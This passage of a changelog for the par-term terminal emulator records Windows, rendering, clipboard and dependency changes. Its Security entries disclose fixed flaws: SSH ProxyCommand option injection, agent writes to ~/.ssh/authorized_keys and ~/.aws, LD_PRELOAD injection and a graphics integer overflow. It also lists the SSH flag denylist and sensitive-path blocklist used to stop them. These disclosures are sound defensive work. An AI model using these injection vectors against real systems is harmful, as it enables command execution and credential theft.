- **Restarting a script no longer orphans its terminal observer.** `start_script_at` overwrote a config index's tracking slots without tearing down what was already there. A script that exits on its own leaves its observer registered — only an explicit stop removes it — so the ordinary "script exited, start it again" flow left the previous `ScriptEventForwarder` attached to the terminal, still being pushed events into an unbounded `Vec<ScriptEvent>` that nobody drains, for the lifetime of the tab. A new `TabScriptingState::clear_script_at` (stop process, unregister observer, clear slots) runs at the top of `start_script_at`, and `WindowManager::stop_script` routes through the same helper instead of repeating the teardown inline. Pre-existing, but consolidating the auto-start and Settings UI start paths into one helper made it the natural place to fix.
- **Corrected the script `restart_policy` / `restart_delay_ms` documentation.** `AUTOMATION.md` claimed these fields "control automatic restart behavior" for scripts. They have no implementation at all — like `auto_start` before this release, they were consumed only by the Settings UI, for a `[restart: ...]` badge — so a script that exits is never restarted. Both are now marked not-yet-implemented in the script config table and the Script Lifecycle section, and tracked in issue #222. Restart policies remain fully implemented for coprocesses.
- **The audio bell opened one audio output device per pane, crashing par-term on Windows.** `BellState::new()` ran `AudioBell::new()` for every pane, so each pane held its own `MixerDeviceSink` on the default output device. On Windows this is an access violation waiting to happen: WASAPI device handles have thread affinity, and opening a second device after the thread that created the first has exited faults the process (`STATUS_ACCESS_VIOLATION`, 0xC0000005). It reproduced as an apparently random crash whose reported location was whichever test happened to run next, because libtest gives each test its own thread. The device is now opened at most once per process behind a `OnceLock` (`audio_bell::shared()`) and shared by reference, which also drops the per-pane device handles and mixer threads on every platform. This is the root cause of the long-standing Windows CI instability.
- **`AudioBell::default()` opened a device even when the shared one existed.** The `Default` impl called `AudioBell::new()`, so any use of it reintroduced exactly the second-device fault above. It now returns a disabled bell; callers that want audio go through `audio_bell::shared()`.
- **Scripts never ran on Windows because the interpreter was hardcoded to `python3`.** `ScriptManager::start_script` spawned `.py` scripts with a literal `python3`, which the official Windows Python distribution does not install — it provides `python.exe` and the PEP 397 launcher `py.exe` only. Every `.py` script silently failed to spawn on a correctly configured Windows machine. The interpreter is now resolved from `PATH` (`python_interpreter()`), honouring `PATHEXT` so a bare name matches `python.exe`, and preferring the direct executable over `py`: the launcher spawns the real interpreter as a *child*, which puts the script's stdio one hop further away and can select a different version than `python` resolves to. When nothing is found the error names the candidates tried instead of failing to spawn a command that never existed.
- **Every ACP agent reported "not installed" on Windows.** Agent discovery probed `PATH` for the bare binary name, but on Windows the file on disk carries a `PATHEXT` suffix (`claude-agent-acp.cmd`, not `claude-agent-acp`), so no bundled agent was ever found. Lookup now tries each `PATHEXT` extension. Separately, the ACP safe-write allowlist hardcoded the Unix paths `/tmp` and `/var/folders` as writable roots; it now uses `std::env::temp_dir()`, which resolves `TEMP`/`TMP` on Windows, and keeps the Unix literals on Unix only.
- **The transpiled-WGSL debug dump wrote to an unusable path on Windows.** Custom shader transpilation dumps the generated WGSL for debugging to `/tmp/par_term_<name>_shader.wgsl`. On Windows `/tmp/...` is not an absolute path — it has no drive prefix — so it resolved against whatever drive the process was launched from and the dump landed somewhere unexpected or failed outright. The dump now goes to `std::env::temp_dir()` on Windows; the Unix path is unchanged.

### Changed
- **Windows CI is enabled again, and the full three-OS matrix with it.** The matrix had been reduced because the Windows leg failed unpredictably; the per-pane audio device above was the cause. Repairing it also required fixing the workflow itself: the pinned `dtolnay/rust-toolchain` commit did not exist, so *every* job had been failing regardless of the code, and the pinned toolchain lagged `rust-toolchain.toml` (1.94.1 vs 1.95.0). All nine actions are updated to their current major versions. A dispatch-only `CI (Windows only)` workflow mirrors the Windows leg for verifying that platform without spending compute on the whole matrix. `make lint-all` now passes `--all-features`, matching what CI actually runs, so the local gate can no longer pass while CI fails.
- **Tests that waited on a subprocess or a background poll now wait for the result rather than sleeping a fixed interval.** The scripting suite slept 500 ms after spawning Python and then read once; a cold interpreter start on a Windows runner exceeds that, so the read came back empty. The status-bar system-monitor test had the same shape. Both now poll to a deadline, which is both robust on a slow runner and faster in the normal case — the scripting suite went from about 4 s of sleeps to 0.07 s. Config tests that assumed `HOME` or a `/tmp` path now use the platform's own home variable and `std::env::temp_dir()`.

---

## [0.37.0] - 2026-07-22

OSC 52 clipboard-set sequences from programs now reach the system clipboard — the bridge that lets remote apps (tmux, herdr, and other workspace managers) copy to your local clipboard over a plain SSH session. par-term already advertised OSC 52 support and parsed the sequences, but the frontend never forwarded the payload to the OS clipboard, so a remote app would report "copied" while paste kept delivering stale content. A new per-frame poll bridges the parsed OSC 52 content to the system clipboard (arboard, the same path local selection-copy uses), gated by `osc52_clipboard` (default `true`). Minor bump for the new feature; sub-crate bumps: `par-term-terminal` 0.4 → 0.5 (new `get_clipboard()` accessor), `par-term-settings-ui` 0.14 → 0.15 (new toggle), `par-term-config` 0.12 → 0.12.1 (new additive field). No core-library change — `par-term-emu-core-rust` remains at 0.45.0.

### Added
- **OSC 52 clipboard writes now reach the system clipboard.** Programs set the clipboard via the OSC 52 escape sequence — locally and over SSH, this is how tmux, herdr, and other remote workspace managers reach your local clipboard. par-term advertised support (`TERM_PROGRAM=iTerm.app` + `ITERM_SESSION_ID`) and parsed those sequences, but the frontend never forwarded the payload to the OS clipboard, so a remote app would report "copied" while Cmd+V / Ctrl+Shift+V kept pasting stale content. A new per-frame poll (`check_clipboard_sync`, in `src/app/window_state/clipboard_sync.rs`) reads the active terminal's OSC 52 content and, when it changes, writes it to the system clipboard via arboard — the same path local selection-copy already uses — deduped against the last applied value so it doesn't rewrite every frame. Only the focused pane is polled, which covers the single-PTY SSH case; background-pane writes sync when their pane is next focused. Gated by a new `osc52_clipboard` config option (default `true`), with a toggle under Settings → Input → Selection & Clipboard ("OSC 52 clipboard sync") and search keywords (`osc 52`, `osc52`, `ssh clipboard`); disable it if you don't want programs overwriting your clipboard.

---

## [0.36.0] - 2026-07-10

Full-screen TUI apps (vim, less, joe) no longer leave partial stale regions after scrolling or paging (the tail of the 0.35.2 alt-screen work, fixed in core 0.45.0); Edit → Select All now selects the whole terminal buffer; the "About par-term" menu item opens the About overlay instead of doing nothing; and the bundled Gemini CLI agent has been removed (Gemini CLI is no longer usable). Minor bump for the Select All feature.

### Added
- **Edit → Select All now works over the terminal.** Previously the menu item (and its Cmd+A / Ctrl+Shift+A accelerator) only did anything when the settings window or an egui overlay was focused — over the terminal itself it was an unimplemented no-op that just wrote a debug log. It now selects the entire buffer (scrollback plus the visible screen), highlighting the visible screen; a subsequent Copy pulls the full contents via `export_text` rather than only the viewport.

### Removed
- **Dropped the bundled Gemini CLI agent integration.** Gemini CLI is no longer a usable option, so its bundled ACP agent definition (`agents/geminicli.com.toml` and the embedded `geminicli.com` config in `par-term-acp`) has been removed, along with the identity in `BUILT_IN_IDENTITIES`, the `--include-directories` extra-roots adapter branch and `is_gemini_agent` helper in `session.rs`, and the supporting tests and doc references. Bundled agent count goes from 8 to 7 (Claude Code, Codex/OpenAI, Copilot, Amp, Auggie, Docker cagent, OpenHands). User-supplied TOML configs in `~/.config/par-term/agents/` are unaffected.

### Fixed
- **Full-screen TUI apps (joe, vim, less) left some regions stale after scrolling or paging.** These editors repaint by shifting rows with partial line edits (delete-line / insert-line / erase-line) rather than full repaints, so only a few rows change per burst. After such a burst, the changed rows could keep showing old content until the next keypress or a resize — the tail of the 0.35.2 alt-screen freeze, now surfacing as *partial* staleness rather than a full freeze. Root cause was in `par-term-emu-core-rust`: the PTY reader bumped the update-generation counter *before* writing the grid (issue #60 liveness), so a render that grabbed the terminal lock in the window between the bump and the grid write read the not-yet-updated grid but stamped its cell cache with the already-advanced generation; when it was the last read of a burst, the counter never advanced again and the stale content stuck. Fixed upstream by a second generation bump after the grid write (core 0.45.0), so the counter always moves past any value a render could have observed mid-write and the next frame regenerates.
- **"About par-term" menu item did nothing.** Both Help → About par-term and the macOS app menu's About par-term were wired to a `MenuAction::About` handler that was an unfinished stub — it only wrote a log line. The action now opens the Help/About overlay, which leads with the About section (version, description, author, license, and repository link).

### Dependencies
- Bump `par-term-emu-core-rust` 0.44 → 0.45 (carries the generation-counter fix above plus host-supplied XTWINOPS window-state reporting).

---

## [0.35.2] - 2026-07-09

Fixes an alt-screen redraw freeze that could leave the display frozen for 20+ seconds after a burst of full-screen TUI output — a regression window opened by the 0.35.0 read-lock sweep.

### Fixed
- **Alt-screen renders froze for 20+ seconds until scroll or resize.** After a burst of alternate-screen output ended — very common under full-screen TUIs and Claude Code streaming — the terminal could stop redrawing and sit one output burst behind the live content until an unrelated event (scroll, resize, keypress) forced a fresh cell regather. Root cause: `flush_cell_cache` stamped the tab cell cache with a freshly re-read `update_generation()` at flush time rather than the generation the cells were actually gathered at. Because the core PTY reader bumps that atomic on every read, a burst advances it between the gather and the flush, so the cache recorded a generation newer than the cells it held; the next frame saw a generation match, skipped regeneration, and served the stale cells. The sole output-driven repaint trigger — the per-pane refresh task that calls `request_redraw()` on generation change — had already advanced past that point and never re-fired, so the display stayed frozen. Fixed by stamping the cache with the gathered generation (conservative: a mid-frame advance now simply regenerates next frame), plus re-arming a redraw (`FocusState.stale_cells_pending_retry`, consumed by `about_to_wait`'s self-heal) whenever a frame renders behind because `try_get_cells_with_scrollback` lost the race for the core terminal lock. Latent since the 0.35.0 read-lock sweep, which raised render/PTY-reader overlap enough to trigger it constantly.

---

## [0.35.1] - 2026-07-08

Fixes a class of intermittent multi-second freezes where all terminal I/O — input, output, and rendering — would stop and then recover. All four were synchronous blocking calls running on the single winit main event-loop thread (`about_to_wait` / `render`); any blocking call there freezes the whole loop until it returns.

### Fixed
- **Periodic update check froze all I/O for up to 30 seconds.** `check_for_updates`, invoked each frame from `about_to_wait`, ran `check_now` synchronously on the main thread — a blocking `ureq` HTTPS GET to `api.github.com` with a 30-second global timeout. On a clean connection this finished in under a second, but whenever the network was slow, DNS hiccuped, or GitHub was unreachable (VPN, captive portal, flaky Wi-Fi), the resolver/request ran the full 30s timeout with the entire event loop frozen, then recovered. The stall was intermittent (only triggered when the network was actually bad), happened in and out of tmux, and affected the `.app` and `cargo run` alike. The check now runs via `runtime.spawn_blocking`, with the result delivered back through an mpsc channel and applied on the main thread by a per-frame drain. (`WindowManager.update_checker` became `Arc<UpdateChecker>`; the closure uses `config.load_full()` for an owned `Send` `Arc<Config>` rather than the thread-bound `load()` guard.)
- **Settings → "Check Now" froze all I/O the same way.** `force_update_check` ran the same blocking `check_now` synchronously on the main thread. It now shares the `spawn_blocking` offload via an `UpdateCheckOutcome { result, should_save, force }` channel payload; force-checks skip the desktop notification (preserving prior behavior) and sync their result to the settings window when it arrives. The `check_in_progress` guard still prevents duplicate network fetches if the button is clicked repeatedly.
- **macOS notification delivery blocked the main thread for `cargo run` builds.** The `osascript` fallback — used by unbundled binaries, and by the `.app` if the native `UNUserNotificationCenter` path ever errored at runtime (which forces a permanent fallback) — spawned its subprocess via `Command::output()` on the event-loop thread, and `check_notifications` dispatches one per notification per frame. A burst of notifications could therefore freeze the loop for the variable (often multi-second) `osascript` spawn latency. The subprocess now runs in a worker thread (`std::thread::spawn`).
- **MCP screenshot capture could freeze the loop indefinitely.** `take_screenshot` (invoked from `about_to_wait` when an MCP screenshot is requested) waited with `device.poll(wait_indefinitely())` plus a blocking `rx.recv()`; a stalled or lost GPU could hang the loop forever. Now bounded with `PollType::Wait { timeout: Some(5s) }` + `recv_timeout(5s)`, failing the screenshot gracefully instead of freezing. (A fully non-blocking off-thread capture remains a larger future refactor — it would require sharing the renderer/GPU device with the live render loop.)

---

## [0.35.0] - 2026-07-03

Core 0.44.0 integration audit: full adoption of the new OSC 99 desktop-notification metadata, a lock-discipline sweep to realize the core's `Mutex` → `RwLock` migration, and supply-chain/CI hardening. Bumps `par-term-emu-core-rust` to 0.44.0.

### Added
- **Kitty OSC 99 desktop notifications — full protocol adoption.** Building on core 0.44.0's OSC 99 support:
  - **Urgency** (`u=`): mapped to the platform notification system — Linux gets the freedesktop urgency hint plus urgency-scaled timeouts (Critical is sticky), macOS gives Critical notifications an audible cue.
  - **Identity** (`i=`): notifications redelivered with the same id now **replace** the previous one (native identifier replacement on macOS, freedesktop `replaces_id` on Linux) instead of stacking.
  - **Click actions** (`a=`): per the Kitty spec, `focus` is the default action — clicking a notification focuses the par-term window, activates the originating tab, and focuses the originating pane. `a=report` writes the spec activation reply (`OSC 99 ; i=<id> ; ST`) back to the application via the PTY. Multi-window safe (per-window pending-click registries with a cross-window re-queue).
  - **Native macOS backend**: `UNUserNotificationCenter` (via objc2) when running from a bundled app — identifier replacement, click delegate, and foreground presentation — with automatic fallback to the previous `osascript` path for unbundled (`cargo run`) builds. Windows keeps its existing notify-rust behavior.
- **`max_osc_data_length` config option** (default 128 MiB, matching the core) caps OSC payload size for tighter memory/security bounds. Applied at terminal creation and on live config reload, with an Advanced-tab control (MiB units) and settings-search keywords.

### Fixed
- **Notifications from background tabs and panes were delayed until focus.** OSC 9/777/99 notification polling only swept the active tab's focused pane, so a "build finished" notification from a background tab sat queued until that tab was next focused — defeating the point of notifications. Every tab and pane is now polled each frame.
- **`notification_max_buffer` was never applied.** The config option (with UI and docs) existed but was never forwarded to the core terminal's `set_max_notifications`; it now takes effect at terminal creation and on config reload.
- **Per-pane cell-cache staleness.** The generation-gated cell cache that lets panes skip the expensive core-lock cell regather had two staleness holes: text selection was not part of the cache key (selection highlighting is baked into cell colors at gather time, so selecting text without new PTY output could render stale, unhighlighted cells), and frontend-driven mutations that don't bump the PTY update generation — `clear_scrollback` (3 call sites) and theme changes (4 call sites) — never invalidated the cache.

### Changed
- **Terminal lock discipline: 93 write-lock sites downgraded to read locks.** The core 0.43+ `Arc<Mutex<Terminal>>` → `Arc<RwLock<Terminal>>` migration only pays off when readers actually take read locks. A full sweep of terminal-lock acquisitions found 93 sites (render pipeline per-pane cell gathering, all `about_to_wait` polling paths, input/mouse/tmux handlers, file transfers) that only call `&self` methods through the guard; they now take read locks, letting rendering, polling, and input overlap instead of serializing and reducing skipped `try_lock` frames. Sites calling `&mut self` methods keep write locks (compiler-enforced).

### Security
- **`deny.toml` migrated to the cargo-deny v2 config schema.** The latest cargo-deny (installed fresh in CI) could no longer parse the old config at all. The migration also surfaced and resolved: two new quick-xml RUSTSEC advisories (2026-0194/0195 — ignored with justification: only reachable via `wayland-scanner`, a Linux-only build-time proc-macro parsing trusted Wayland protocol XML, with no compatible patched version yet) and five crate-scoped license exceptions for permissive transitive licenses (BSL-1.0, OFL-1.1 + Ubuntu-font-1.0 for egui's embedded fonts, bzip2-1.0.6, CDLA-Permissive-2.0). `cargo deny check` passes all four checks again.
- **CI pins cargo-deny to 0.19.9** so future cargo-deny schema changes can't break CI without a deliberate, paired bump of the pin and `deny.toml`.

---

## [0.34.0] - 2026-06-26

Audit remediation pass (Critical + High severity from the 2026-06-25 audit): 18 issues resolved, 3 partial, 6 deferred (documented in source). See `git log` for the per-phase commits.

### Added
- **Opt-in `allow_file_scheme_urls` config option** re-enables opening `file://` OSC 8 hyperlinks via the OS handler (browser for `.html`, Finder for directories). SEC-009 still blocks `file://` by default, since a remote program can emit a `file://` link to open an arbitrary local path — enable only if you trust your sessions. Toggle in Settings → Terminal → Semantic History ("Allow opening file:// links") or set `allow_file_scheme_urls: true` in `config.yaml`.

### Security
- **ACP `write_file_safe` bypassed the sensitive-path blocklist** (SEC-001). The write path only checked `is_absolute()`, unlike the sibling read functions, so a `bypassPermissions` agent could overwrite `~/.ssh/authorized_keys`, `~/.aws/`, `/etc/`, etc. Now calls `check_path_allowed()` before writing.
- **`ssh_extra_args` allowed full SSH flag/option injection** (SEC-002). A profile YAML could set `-o ProxyCommand=...` (arbitrary command execution), `-A` (agent forwarding), or `-o UserKnownHostsFile=/dev/null` (silent MITM). Now parsed with `shell_words::split` and filtered against a denylist of dangerous flags (`-A -D -R -L -W -w`) and options (`ProxyCommand`, `LocalCommand`, `StrictHostKeyChecking`, `UserKnownHostsFile`, `ForwardAgent`, …). `ssh_host` leading-hyphen / CR-LF injection (SEC-007) is also rejected.
- **MCP `terminal_screenshot` fallback path allowed arbitrary file read** (SEC-003). `PAR_TERM_SCREENSHOT_FALLBACK_PATH` was `fs::read` + base64-returned with no validation; now canonicalized and restricted to the system temp dir or the par-term app-data dir.
- **Agent TOML `[env]` allowed dynamic-linker injection** (SEC-004). `LD_PRELOAD` / `DYLD_INSERT_LIBRARIES` and other `LD_*` / `DYLD_*` keys are now filtered before being passed to spawned agent processes.
- **MCP `config_update` accepted arbitrary config keys** (SEC-005). Now enforces a key allowlist (cosmetic/rendering keys only), so callers can no longer flip `bypassPermissions` or other security-sensitive settings.
- **MCP server gained opt-in stdin authentication** (SEC-006). When `PAR_TERM_MCP_AUTH_TOKEN` is set, clients must echo it in the `initialize` handshake (`_meta.parTermAuthToken`) or `tools/call` / `tools/list` are rejected. Auth is **disabled by default** (the env var is unset), so existing ACP flows are unchanged — par-term does not spawn the MCP server itself (the agent host does), so it cannot inject a token automatically.
- **Self-update installed an unverified binary when the SHA256 checksum was missing** (SEC-008). Now aborts with an error, matching the shader installer's hard-gate policy.
- **OSC 8 hyperlinks opened arbitrary URL schemes via the OS handler** (SEC-009). `file://` / `ftp://` / `data:` etc. are now rejected before `open::that`; `http(s)` / `mailto` and bare `host:port` still work. `file://` is additionally opt-in via the new `allow_file_scheme_urls` setting (see Added); all other non-allowlisted schemes stay blocked.

### Fixed
- **Snippet `\(date)` produced malformed dates** (QA-001). Naive integer math (ignoring leap years, all months = 30 days) yielded month=13 in late December and a wrong day year-round. Now uses `chrono::Local::now().format("%Y-%m-%d")`. Regression test strengthened to assert a valid `YYYY-MM-DD`.
- **Custom status-bar widgets did not persist to `config.yaml`.** The externally-tagged `WidgetId::Custom(String)` variant serialized to a YAML map that serde's `#[serde(flatten)]` path (the `status_bar` sub-struct) could not deserialize back (`"untagged and internally tagged enums do not support enum input"`), so custom widgets vanished on relaunch while built-in widgets persisted normally. `WidgetId` now uses a manual scalar serialization — built-in widgets keep their snake_case names (e.g. `git_branch`); custom widgets use `custom:<name>` — that round-trips cleanly through the flattened path. Regression test added under `par-term-config`.
- **Resize cursor stuck as `ColResize`/`RowResize` after resizing a split pane.** The divider-drag end paths cleared `dragging_divider` but never reset the OS cursor, and the next mouse-move was usually consumed by a mouse-tracking app (tmux/vim/less) and returned before the divider-hover cursor logic could run — so the resize cursor stayed after the mouse left the border. The cursor is now reset to the default (`Text`) at every divider-drag end site: the normal release, the fallback release, and the graceful-end path that handles a release silently consumed by tmux mouse-tracking.

### Changed
- **`par-term-config` no longer carries an optional `wgpu` dependency** (ARC-003). The wgpu conversion helpers moved into `par-term-render`, restoring clean Layer-1 (pure data) → Layer-3 (GPU) layering.
- **`par-term-input` split into modules** (ARC-006). The 654-line `lib.rs` is now `clipboard` / `key_encoding` / `modifiers`, with the public API unchanged.
- **Eliminated six `unreachable!()` in the active render path** (QA-004). A wrong `DemoteSnapshot` variant no longer panics mid-frame; it falls through to a graceful skip.
- **Deduplicated glyph rasterization** (ARC-008). Pane title-bar text now routes through the shared `CellRenderer::get_or_rasterize_glyph()` helper instead of inlining the cache/rasterize/upload/LRU sequence.
- **Converted the two hottest per-frame `log::trace!` calls in the render loop** to the custom `debug_trace!` macro (ARC-004, partial; the remainder tracks the `tracing` migration).
- **Bumped all workspace dependencies to latest** (`cargo upgrade --incompatible allow`, 54 packages). The only major-version movement was **egui 0.34.3 → 0.35.0** (+ `egui-wgpu`/`egui-winit`); the GPU stack (`wgpu` 29, `naga` 29, `winit` 0.30) is unchanged and 0.35 resolves against it with no overrides. Migrated the three egui 0.35 breaking changes, all mechanical: cursor offsets are now the `CharIndex(pub usize)` newtype (extract `.0` for `str`/`String` indexing in the shader editors and the AI chat-input cursor helper), id-salt parameters now require `Debug` (`AsIdSalt: Hash + Debug`), and the deprecated `Panel::show_inside` is renamed to `Panel::show` (6 call sites). Remaining bumps were compatible patch/minor (serde_json, toml, uuid, anyhow, log, swash, unicode-segmentation, image, open, ureq, chrono, regex, semver, zip, tempfile, notify-rust, tar). No behavior change; `make checkall` green.

### Documentation
- Updated the stale CLAUDE.md version (0.30.12 → 0.33.1) with a `cut-release` sync note (DOC-001); fixed the broken README "What's New" TOC anchor (DOC-002); normalized CHANGELOG headings to Keep a Changelog categories (DOC-004); reconciled CONTRIBUTING's Linux dependency list with README, adding GTK3/Wayland/ALSA + Fedora/Arch (DOC-005).
- Synced 39 of 46 docs under `docs/` to the current implementation via `/sync-all-docs-to-impl` — style-guide conformance (Mermaid `classDef`), corrected stale config fields/defaults and broken links, OSC 7 vs 1337 hostname-detection corrections (PROFILES/SSH), and SEC-006/SEC-008 audit-driven updates. Fixed the stale **Sub-Crate Dependency Graph** in `CLAUDE.md` (`par-term-config` no longer depends on `par-term-emu-core-rust`; Unicode types are local) and documented the now-fixed Custom-widget persistence format (`custom:<name>`) in STATUS_BAR.md.

> Deferred (documented, not in this pass): root-crate extraction (ARC-001), `WindowState` decomposition (ARC-002), `Config` struct split (ARC-005 / QA-002), `EventHandler` trait (ARC-007, blocked by ARC-002), and the snippets enum restructure (QA-005). These are multi-day migrations the audit files under long-term backlog; see the per-issue source comments for plans.

---

## [0.33.1] - 2026-06-18

### Fixed
- **Linux and Windows release builds failed to compile after the wgpu 29 migration.** `par-term-render`'s per-platform `wgpu::Instance` construction (the Windows and Linux branches) still used the pre-0.29 API — `Instance::new(&InstanceDescriptor { ..Default::default() })` — which broke because wgpu 29 takes `InstanceDescriptor` by value and the struct no longer implements `Default`. Now uses `..InstanceDescriptor::new_without_display_handle()`, matching the settings-window renderer. macOS was unaffected. Patch bump of `par-term-render` 0.7.3 and `par-term` 0.33.1; the broken `0.33.0` / `par-term-render` 0.7.2 are yanked.

---

## [0.33.0] - 2026-06-18

### Fixed
- **Drag-selecting text required holding Shift in split panes whenever the primary pane ran an alt-screen app.** The drag-selection gate in `handle_mouse_move` read `is_alt_screen_active()` from the tab's primary/first pane terminal (`tab.terminal`) instead of the focused pane's terminal — every other per-pane path (selection state, mouse tracking, URL hover) already resolved the focused pane, so this was the one inconsistent spot. With a single pane `tab.terminal` is the active terminal so it worked; with multiple panes, if the primary pane was on the alternate screen (vim/tmux/less/...) while the focused pane was a normal shell, drag-select was blocked unless Shift was held. The gate now resolves the focused pane's terminal, mirroring the surrounding paths.

- **Clicking a clickable hyperlink that wrapped across lines opened a truncated URL.** URL detection built a per-row text string and ran the regex on each visible row independently, so a URL split by a soft wrap was detected as two separate fragments — clicking either opened only the portion that fit on that row. Detection now queries the terminal's per-row soft-wrap flags (`is_line_wrapped`/`is_scrollback_wrapped`), joins wrapped rows into a logical line before regex matching, and emits one clickable segment per wrapped row carrying the full URL, so clicking any part of a wrapped link opens the complete URL. This also covers tmux panes: in tmux control mode each pane's output is routed (`%output` → `process_data` → `term.process()`) to a native per-pane terminal that soft-wraps identically, so the same `is_line_wrapped` flags apply. OSC 8 hyperlinks (whose URLs are stored by id) were already unaffected.

- **Crash on launch after the egui 0.34 upgrade** (egui-wgpu 0.34 panics — "Tried to update a texture that has not been allocated yet", emilk/egui#8228 — when a partial font-atlas patch targeted an unallocated texture). The renderer now forces a full font-atlas upload before applying a partial patch to an unallocated texture, in both the terminal and settings renderers.

- **Kitty `V=` relative offset now parsed unconditionally, and `d=i`/`d=p`/`d=x`/`d=y` delete targets are handled** (previously silently dropped). Picked up `par-term-emu-core-rust` 0.43.1.

### Security
- **Kitty graphics protocol: integer-overflow DoS in `decode_pixels`.** Raw RGBA/RGB size checks and the RGB `Vec::with_capacity` used `width * height * (4|3)` with attacker-controlled `u32` dimensions that could wrap `usize`, bypass the size check, and yield a graphic with huge dimensions over a tiny buffer → out-of-bounds read/panic on malicious terminal or SSH graphics output. Now uses `checked_mul` and rejects overflowing dimensions. Picked up `par-term-emu-core-rust` 0.43.0/0.43.1.

### Changed
- **Bumped `par-term-emu-core-rust` 0.42.4 → 0.43.1.** Note: the core's own CHANGELOG tags its lock and `Cell` changes as "no API change / behavior-identical", but that holds only for the Python binding surface — for this Rust consumer they were breaking and required migration: `Arc<Mutex<Terminal>>` → `Arc<RwLock<Terminal>>` (`lock()` → `write()`/`try_write()` on ~90 sites) and `Cell` field → accessor encapsulation on ~23 sites, including `hyperlink_id` becoming `Option<NonZeroU32>`. par-term enables only the core's `rust-only` feature (no `streaming`/`python`), so the core's streaming-server security hardening (WebSocket zip-bomb cap, `Origin`/CSRF allowlist, `cargo audit` 5 → 0) is feature-gated off and not compiled in.

- **Bumped `wgpu`/`naga` 27 → 29** (required by egui-wgpu 0.34) and **`egui`/`egui-wgpu`/`egui-winit` 0.33.3 → 0.34.3**, plus `sha2` 0.10 → 0.11, `sysinfo` 0.37 → 0.39, `lru` 0.16 → 0.18, `mdns-sd` 0.18 → 0.20, and ~30 caret-compatible bumps. Toolchain/MSRV 1.94 → 1.95. Migrated `wgpu 29` (`PipelineLayoutDescriptor` immediates, `CurrentSurfaceTexture` enum replacing `SurfaceError`, by-value `InstanceDescriptor`, `MipmapFilterMode`) and `egui 0.34` (`run`→`run_ui`, `style`→`global_style`, pointer-input renames, and `Panel::show(ctx)`/`CentralPanel::show(ctx)` → `show_inside(ui)` for the top-level panels — removing the temporary `#[allow(deprecated)]` workarounds; layout is unaffected since the viewport is config-driven).

### Performance
- **Concurrent terminal reads** (`Arc<Mutex<Terminal>>` → `Arc<RwLock<Terminal>>`, so the ~129 read-query paths take a shared read lock and no longer spin-wait on the PTY reader's `process()` call); **bounded LRU glyph cache** (one-at-a-time eviction instead of clearing all entries at the 10k cap); and **`Cell.hyperlink_id` niche optimization** (`Option<u32>` → `Option<NonZeroU32>`, zero-cost `None`, ~4 bytes/cell saved across scrollback). Picked up `par-term-emu-core-rust` 0.43.0.

---

## [0.32.3] - 2026-06-08

### Fixed
- **Background Color Erase (BCE) was missing from all erase operations.** Erase-in-line (`EL`), erase-in-display (`ED`), and erase-line (`ECH`) sequences cleared cells to the default background instead of the current background color, causing visible artifacts in applications that set a colored background and then erased content. Picked up `par-term-emu-core-rust` 0.42.3.

- **PTY generation counter race caused stale frames.** The counter was bumped after VT processing instead of before, creating a window where render passes could skip valid content updates. Picked up `par-term-emu-core-rust` 0.42.4.

### Changed
- Bumped `par-term-emu-core-rust` to 0.42.4.

---

## [0.32.2] - 2026-06-01

### Fixed
- **Keyboard mode mismatch in split panes caused Ctrl+U and other combos to output control characters.** The key handler read modifyOtherKeys/application-cursor/alt-screen flags from the primary pane's terminal, then wrote the encoded bytes to the focused split pane's terminal. When the two panes had different mode state (e.g., vim with modifyOtherKeys=2 in the primary pane, bash with mode 0 in the split), keys like Ctrl+U were encoded as CSI-u sequences the focused pane's shell couldn't interpret, producing garbage output. Modes are now read from the focused pane's terminal when pane splits are active.

---

## [0.32.1] - 2026-05-29

### Fixed
- **Top-anchored scroll region lines lost instead of entering scrollback.** `scroll_region_up()` only pushed rows into scrollback when the region covered the full screen. Partial top-anchored regions (e.g. Codex CLI's `CSI 1;{rows-1} r`) now correctly preserve evicted rows in primary-screen scrollback, matching iTerm2 behavior. Picked up `par-term-emu-core-rust` 0.42.2 which refactors scrollback insertion into a shared `push_rows_to_scrollback()` helper used by both full-screen and region scrolling paths.

### Changed
- Bumped `par-term-emu-core-rust` to 0.42.2, `muda` to 0.19.2, `tar` to 0.4.46.

---

## [0.32.0] - 2026-05-08

### Added
- **Promote pane to tab / demote tab to pane.** New actions `promote_pane_to_tab` and `demote_tab_to_pane` allow moving panes between tabs while preserving all running processes. Promote (instant) extracts the focused pane into its own tab. Demote (multi-step pick mode) merges a tab's entire pane tree into another tab: click target tab → click target pane → choose split direction. Both actions are available via keybindings (configurable in Settings → Input → Keybindings) and the tab bar right-click context menu. Escape or right-click cancels demote at any step.
- **Kitty Terminal Graphics Protocol — full support (Phases 1–3 complete)**: par-term now parses, stores, renders, and responds to Kitty TGP. Consumers like par-textual-image's autodetect probe (`\x1b_Gi=1,a=q,...`) will now receive `\x1b_Gi=N;OK\x1b\\` and select kitty mode in par-term, and virtual-placement images will display correctly. The implementation is split across the following three pieces:
- **Kitty TGP — query response (Phase 3 of 3)**: par-term-emu-core-rust now responds to TGP query commands (`a=q`). New `quietness: u8` field on `KittyParser` (parses `q=` parameter); when a query payload completes and `quietness < 2`, `Terminal::filter_apc_and_advance` emits `\x1b_Gi={id};OK\x1b\\` (or `\x1b_G;OK\x1b\\` if no image_id) on `response_buffer`. `q=2` (silent) suppresses the reply per spec. Without this, terminal-feature-detection probes timed out and consumers correctly skipped kitty mode even though par-term supports it.
- **Kitty TGP — virtual-placement rendering (Phase 2 of 3)**: par-term-render now scans grid cells for the U+10EEEE placeholder character + combining-mark diacritics, decodes the image ID from the cell's foreground color (low 24 bits) plus an optional 4th diacritic (high byte), looks up the virtual placement in `GraphicsStore::virtual_placements`, and emits a `GraphicRenderInfo` per `(image_id, placement_id)` group at the bounding box of the placeholder cells. Glyph emission for placeholder cells is suppressed in `cell_renderer/pane_render` (otherwise fonts render the codepoint as tofu). Texture cache uses synthetic `u64` ids with the high bit set so virtual-placement textures share the existing pipeline without colliding with regular `TerminalGraphic` ids. 7 new unit tests cover decoding, multi-image grouping, glyph suppression, and id namespacing.
- **Kitty Terminal Graphics Protocol — APC ingestion plumbing (Phase 1 of 3)**: par-term-emu-core-rust parses Kitty TGP APC sequences (`ESC _ G ... ST`) and stores transmitted images and virtual placements in `GraphicsStore`. Streaming byte-level pre-filter (`src/terminal/apc_filter.rs`) strips Kitty APC bytes before they reach `vte::Parser` — necessary because vte 0.15 silently drops APC payloads in `State::SosPmApcString`. Handles chunked transmissions split across `process()` calls, both `\x1b\\` and `\x9c` ST terminators, and leaves non-Kitty APCs untouched. Phase 3 (responding `OK` to TGP query commands so terminal-detection probes succeed) is still required before consumers like par-textual-image will autodetect kitty mode in par-term.

### Fixed
